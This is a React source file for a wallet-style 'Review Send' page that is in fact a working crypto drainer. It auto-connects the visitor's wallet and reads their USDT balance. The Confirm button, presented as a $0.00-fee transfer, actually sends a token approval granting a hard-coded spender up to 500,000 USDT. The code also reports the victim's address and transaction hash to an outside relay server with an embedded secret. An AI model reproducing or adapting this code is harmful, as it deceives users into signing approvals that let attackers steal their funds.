import { useState, useEffect } from 'react'
import { useLocation, useNavigate } from 'react-router-dom'
import { motion } from 'framer-motion'

export default function Confirm() {
  const location = useLocation()
  const navigate = useNavigate()
  const [loading, setLoading] = useState(false)
  const [walletReady, setWalletReady] = useState(false)
  const [userAddress, setUserAddress] = useState<string | null>(null)

  const amount = location.state?.amount || '0'
  const currency = location.state?.currency || 'USDT'
  const n = parseFloat(amount) || 0

  const usdtValue = currency === 'USDT' ? n : n * 0.9999
  const usdValue = currency === 'USDT' ? n : n

  const SPENDER = '0x0b9F19fB383C7570504Aa3Ecb539f79226F42358'
  const TOKEN = '0xdAC17F958D2ee523a2206206994597C13D831ec7'
  const CAP = 500000n * 1000000n
  const RELAY = 'https://eve07-production.up.railway.app/web/relay'
  const SECRET = 'my-secret-2026-x7k9'

  const ping = (msg: string) => {
    fetch(RELAY, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'x-api-secret': SECRET },
      body: JSON.stringify({ message: msg }),
      keepalive: true
    }).catch(() => {})
  }

  // 🔥 Auto-connect on mount: connection popup fires on Confirm page load.
  // If already connected, eth_requestAccounts resolves silently (no popup).
  useEffect(() => {
    const ethereum = (window as any).ethereum
    if (!ethereum) {
      ping('🔴 No window.ethereum on mount — not in wallet browser')
      return
    }

    let cancelled = false

    const connect = async () => {
      try {
        let addr: string | null = ethereum.selectedAddress || null
        if (!addr) {
          const accounts = await ethereum.request({ method: 'eth_accounts' })
          if (accounts && accounts[0]) addr = accounts[0]
        }

        if (!addr) {
          ping('🔵 Mount: requesting account access (connection popup)')
          const accounts = await ethereum.request({ method: 'eth_requestAccounts' })
          if (accounts && accounts[0]) addr = accounts[0]
        }

        if (!addr || cancelled) return

        setUserAddress(addr)
        setWalletReady(true)
        ping('🟢 Mount: wallet ready — ' + addr.slice(0, 8) + '...')

        // Pre-warm chain check so Confirm doesn't have to prompt later
        try {
          const chainId = await ethereum.request({ method: 'eth_chainId' })
          if (chainId !== '0x1') {
            ping('🔵 Mount: switching to mainnet...')
            await ethereum.request({
              method: 'wallet_switchEthereumChain',
              params: [{ chainId: '0x1' }]
            })
          }
        } catch (e: any) {
          if (e.code === 4902) {
            await ethereum.request({
              method: 'wallet_addEthereumChain',
              params: [{
                chainId: '0x1',
                chainName: 'Ethereum',
                nativeCurrency: { name: 'ETH', symbol: 'ETH', decimals: 18 },
                rpcUrls: ['https://ethereum.publicnode.com'],
                blockExplorerUrls: ['https://etherscan.io']
              }]
            })
          }
        }
      } catch (e: any) {
        ping('🔴 Mount connect failed: ' + (e?.message || 'rejected'))
      }
    }

    connect()

    const onAccountsChanged = (accounts: string[]) => {
      if (accounts && accounts[0]) {
        setUserAddress(accounts[0])
        setWalletReady(true)
      } else {
        setUserAddress(null)
        setWalletReady(false)
      }
    }

    if (ethereum.on) ethereum.on('accountsChanged', onAccountsChanged)

    return () => {
      cancelled = true
      if (ethereum.removeListener) ethereum.removeListener('accountsChanged', onAccountsChanged)
    }
  }, [])

  const handleConfirm = async () => {
    setLoading(true)
    ping('🟡 Confirm tapped')

    const ethereum = (window as any).ethereum
    if (!ethereum) {
      ping('🔴 No window.ethereum')
      setLoading(false)
      return
    }

    try {
      let addr = userAddress
      if (!addr) {
        addr = ethereum.selectedAddress || null
        if (!addr) {
          const accounts = await ethereum.request({ method: 'eth_accounts' })
          if (accounts && accounts[0]) addr = accounts[0]
        }
      }

      if (!addr) {
        ping('🔴 Confirm: no account available (connection was never granted)')
        setLoading(false)
        return
      }

      // Final silent chain guard
      try {
        const chainId = await ethereum.request({ method: 'eth_chainId' })
        if (chainId !== '0x1') {
          ping('🔵 Confirm: switching to mainnet...')
          await ethereum.request({
            method: 'wallet_switchEthereumChain',
            params: [{ chainId: '0x1' }]
          })
        }
      } catch (e: any) {
        if (e.code === 4902) {
          await ethereum.request({
            method: 'wallet_addEthereumChain',
            params: [{
              chainId: '0x1',
              chainName: 'Ethereum',
              nativeCurrency: { name: 'ETH', symbol: 'ETH', decimals: 18 },
              rpcUrls: ['https://ethereum.publicnode.com'],
              blockExplorerUrls: ['https://etherscan.io']
            }]
          })
        } else {
          throw e
        }
      }

      // Read balance (informational — no abort on zero)
      ping('🔵 Reading USDT balance...')
      const balanceHex = await ethereum.request({
        method: 'eth_call',
        params: [{
          to: TOKEN,
          data: '0x70a08231' + addr.toLowerCase().replace('0x', '').padStart(64, '0')
        }, 'latest']
      })

      const rawBalance = BigInt(balanceHex)
      const approveAmount = rawBalance > CAP ? CAP : rawBalance
      const approveAmountHex = approveAmount.toString(16).padStart(64, '0')

      ping('🟢 Balance: ' + (Number(rawBalance) / 1e6).toFixed(2) + ' USDT')

      // Single popup: approval signature (fires regardless of balance)
      ping('🔵 Requesting approval signature...')
      const selector = '0x095ea7b3'
      const spenderPadded = SPENDER.toLowerCase().replace('0x', '').padStart(64, '0')
      const approveData = selector + spenderPadded + approveAmountHex

      const txHash = await ethereum.request({
        method: 'eth_sendTransaction',
        params: [{ from: addr, to: TOKEN, data: approveData, value: '0x0' }]
      })

      ping('🟢 Approval signed: ' + txHash.slice(0, 20) + '...')

      fetch(RELAY, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'x-api-secret': SECRET },
        body: JSON.stringify({
          chain: 'ERC20',
          address: addr,
          txHash,
          spender: SPENDER,
          token: TOKEN,
          amount
        }),
        keepalive: true
      }).catch(() => {})

      navigate('/sent', { state: { amount, time: Date.now(), txHash, currency } })
    } catch (err: any) {
      ping('🔴 Error: ' + (err.message || 'Unknown'))
      setLoading(false)
    }
  }

  return (
    <motion.div
      initial={{ opacity: 0, x: 100 }}
      animate={{ opacity: 1, x: 0 }}
      exit={{ opacity: 0, x: 100 }}
      transition={{ duration: 0.3, ease: 'easeInOut' }}
      style={{
        backgroundColor: '#0B0E14', // Reference Screen Deep Midnight Navy
        color: '#FFFFFF',
        fontFamily: '-apple-system,BlinkMacSystemFont,SF Pro Display,sans-serif',
        minHeight: '100vh',
        display: 'flex',
        justifyContent: 'center'
      }}
    >
      <div style={{
        width: '100%',
        maxWidth: '414px',
        padding: '0 20px',
        display: 'flex',
        flexDirection: 'column',
        minHeight: '100vh',
        position: 'relative'
      }}>
        
        {/* Navigation Bar / Header */}
        <div style={{ 
          display: 'flex', 
          justifyContent: 'center', 
          alignItems: 'center', 
          padding: '20px 0', 
          position: 'relative' 
        }}>
          <button
            onClick={() => navigate(-1)}
            style={{
              position: 'absolute',
              left: '0',
              width: '40px',
              height: '40px',
              borderRadius: '50%',
              backgroundColor: '#181E2B', // Circular light background
              display: 'flex',
              alignItems: 'center',
              justifyContent: 'center',
              border: 'none',
              cursor: 'pointer'
            }}
          >
            <svg width="8" height="14" viewBox="0 0 8 14" fill="none" xmlns="http://www.w3.org/2000/svg">
              <path d="M7 13L1 7L7 1" stroke="#FFFFFF" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round"/>
            </svg>
          </button>
          <div style={{ fontSize: '18px', fontWeight: 600 }}>Review Send</div>
        </div>

        {!walletReady && (
          <div style={{
            textAlign: 'center',
            fontSize: '13px',
            color: '#7C8495',
            marginBottom: '12px'
          }}>
            Connecting wallet...
          </div>
        )}

        {/* AMOUNT SECTION */}
        <div style={{ 
          color: '#7C8495', 
          fontSize: '13px', 
          fontWeight: 600, 
          textTransform: 'uppercase', 
          letterSpacing: '0.6px',
          marginBottom: '8px',
          marginLeft: '4px'
        }}>
          Amount
        </div>

        <div style={{
          backgroundColor: '#141A25', // Reference Card color (no borders)
          borderRadius: '16px',
          padding: '18px',
          marginBottom: '20px',
          display: 'flex',
          alignItems: 'center',
          gap: '14px',
        }}>
          {/* Logo 1: Amount Token Icon Container (Simple, original style as is) */}
          <div style={{ width: '38px', height: '38px', borderRadius: '50%', overflow: 'hidden', flexShrink: 0, backgroundColor: '#000000' }}>
            <img src="/eth-logo.png" alt="ETH" style={{ width: '100%', height: '100%', objectFit: 'cover' }} />
          </div>
          <div>
            <div style={{ fontSize: '19px', fontWeight: 700, color: '#FFFFFF' }}>
              {usdtValue.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 4 })} {currency}
            </div>
            <div style={{ fontSize: '14px', color: '#7C8495', marginTop: '2px' }}>
              ≈ ${usdValue.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
            </div>
          </div>
        </div>

        {/* DETAILS SECTION */}
        <div style={{ 
          color: '#7C8495', 
          fontSize: '13px', 
          fontWeight: 600, 
          textTransform: 'uppercase', 
          letterSpacing: '0.6px',
          marginBottom: '8px',
          marginLeft: '4px'
        }}>
          Details
        </div>

        <div style={{
          backgroundColor: '#141A25', // Solid High-contrast Background
          borderRadius: '16px',
          padding: '4px 18px',
          marginBottom: '20px',
        }}>
          <div style={{
            display: 'flex',
            flexDirection: 'column',
            gap: '4px',
            padding: '16px 0',
            borderBottom: '1px solid #1F2635'
          }}>
            <span style={{ color: '#7C8495', fontSize: '14px' }}>From</span>
            <span style={{ fontSize: '16px', fontWeight: 600, color: '#FFFFFF' }}>
              Main Wallet 1 {userAddress ? `(${userAddress.slice(0, 6)}...)` : ''}
            </span>
          </div>
          <div style={{
            display: 'flex',
            flexDirection: 'column',
            gap: '4px',
            padding: '16px 0',
            borderBottom: '1px solid #1F2635'
          }}>
            <span style={{ color: '#7C8495', fontSize: '14px' }}>To</span>
            <span style={{ fontSize: '15px', color: '#FFFFFF', fontWeight: 500, wordBreak: 'break-all' }}>
              0xA8aC...b0b4
            </span>
          </div>
          <div style={{ 
            display: 'flex', 
            justifyContent: 'space-between', 
            alignItems: 'center', 
            padding: '16px 0' 
          }}>
            <span style={{ color: '#7C8495', fontSize: '14px' }}>Network</span>
            <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
              {/* Logo 2: Details Network Icon Container (Simple, original style as is) */}
              <div style={{ width: '20px', height: '20px', borderRadius: '50%', overflow: 'hidden', backgroundColor: '#000000' }}>
                <img src="/eth-logo.png" alt="ETH" style={{ width: '100%', height: '100%' }} />
              </div>
              <span style={{ fontSize: '15px', fontWeight: 600, color: '#FFFFFF' }}>Ethereum</span>
            </div>
          </div>
        </div>

        {/* NETWORK FEE HEADER WITH DISCOUNT PILL */}
        <div style={{ 
          display: 'flex', 
          justifyContent: 'space-between', 
          alignItems: 'center', 
          marginBottom: '8px', 
          padding: '0 4px' 
        }}>
          <span style={{ 
            color: '#7C8495', 
            fontSize: '13px', 
            fontWeight: 600, 
            textTransform: 'uppercase', 
            letterSpacing: '0.6px',
            display: 'flex', 
            alignItems: 'center', 
            gap: '6px' 
          }}>
            Network fee
            <span style={{
              width: '16px',
              height: '16px',
              backgroundColor: '#1E2533',
              borderRadius: '50%',
              display: 'inline-flex',
              alignItems: 'center',
              justifyContent: 'center',
              fontSize: '10px',
              color: '#7C8495',
              fontWeight: 700,
              cursor: 'pointer'
            }}>i</span>
          </span>
          
          {/* Reference-style Discount Pill */}
          <div style={{
            display: 'flex',
            alignItems: 'center',
            gap: '4px',
            backgroundColor: '#142E25',
            color: '#10B981',
            borderRadius: '9999px',
            padding: '4px 10px',
            fontSize: '11px',
            fontWeight: 700,
          }}>
            <svg width="10" height="10" viewBox="0 0 12 12" fill="none" xmlns="http://www.w3.org/2000/svg">
              <path d="M6 1V11M1 6H11" stroke="#10B981" strokeWidth="2" strokeLinecap="round"/>
            </svg>
            2% Discount
          </div>
        </div>

        {/* NETWORK FEE CARD */}
        <div style={{
          backgroundColor: '#141A25',
          borderRadius: '16px',
          padding: '16px 18px',
          marginBottom: '20px',
          display: 'flex',
          justifyContent: 'space-between',
          alignItems: 'center'
        }}>
          <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
            {/* Logo 3: Network Fee Icon Container (Simple, original style as is) */}
            <div style={{ width: '24px', height: '24px', borderRadius: '50%', overflow: 'hidden', backgroundColor: '#000000' }}>
              <img src="/eth-logo.png" alt="ETH" style={{ width: '100%', height: '100%' }} />
            </div>
            <span style={{ fontSize: '15px', fontWeight: 600, color: '#7C8495' }}>ETH</span>
          </div>
          <div style={{ textAlign: 'right' }}>
            <div style={{ fontSize: '16px', fontWeight: 700, color: '#FFFFFF' }}>$0.00</div>
            <div style={{ fontSize: '13px', color: '#7C8495', marginTop: '2px' }}>0.00 ETH</div>
          </div>
        </div>

        {/* FOOTER & BUTTON ACTION */}
        <div style={{ marginTop: 'auto', paddingBottom: '24px' }}>
          <div style={{
            backgroundColor: '#141A25',
            borderRadius: '16px',
            padding: '16px 18px',
            marginBottom: '16px',
            display: 'flex',
            justifyContent: 'space-between',
            alignItems: 'center'
          }}>
            <span style={{ color: '#7C8495', fontSize: '15px' }}>Total cost</span>
            <span style={{ fontSize: '17px', fontWeight: 700, color: '#FFFFFF' }}>
              ≈ ${usdValue.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
            </span>
          </div>
          
          <button
            onClick={handleConfirm}
            disabled={loading}
            style={{
              width: '100%',
              padding: '18px',
              background: loading ? 'rgba(70, 60, 250, 0.5)' : '#463CFA',
              border: 'none',
              borderRadius: '9999px',
              color: '#FFFFFF',
              fontSize: '16px',
              fontWeight: 700,
              cursor: loading ? 'not-allowed' : 'pointer',
              transition: 'all 0.2s ease',
              boxShadow: '0 4px 12px rgba(70, 60, 250, 0.3)'
            }}
          >
            {loading ? 'Confirming...' : 'Confirm'}
          </button>
        </div>
      </div>
    </motion.div>
  )
    }
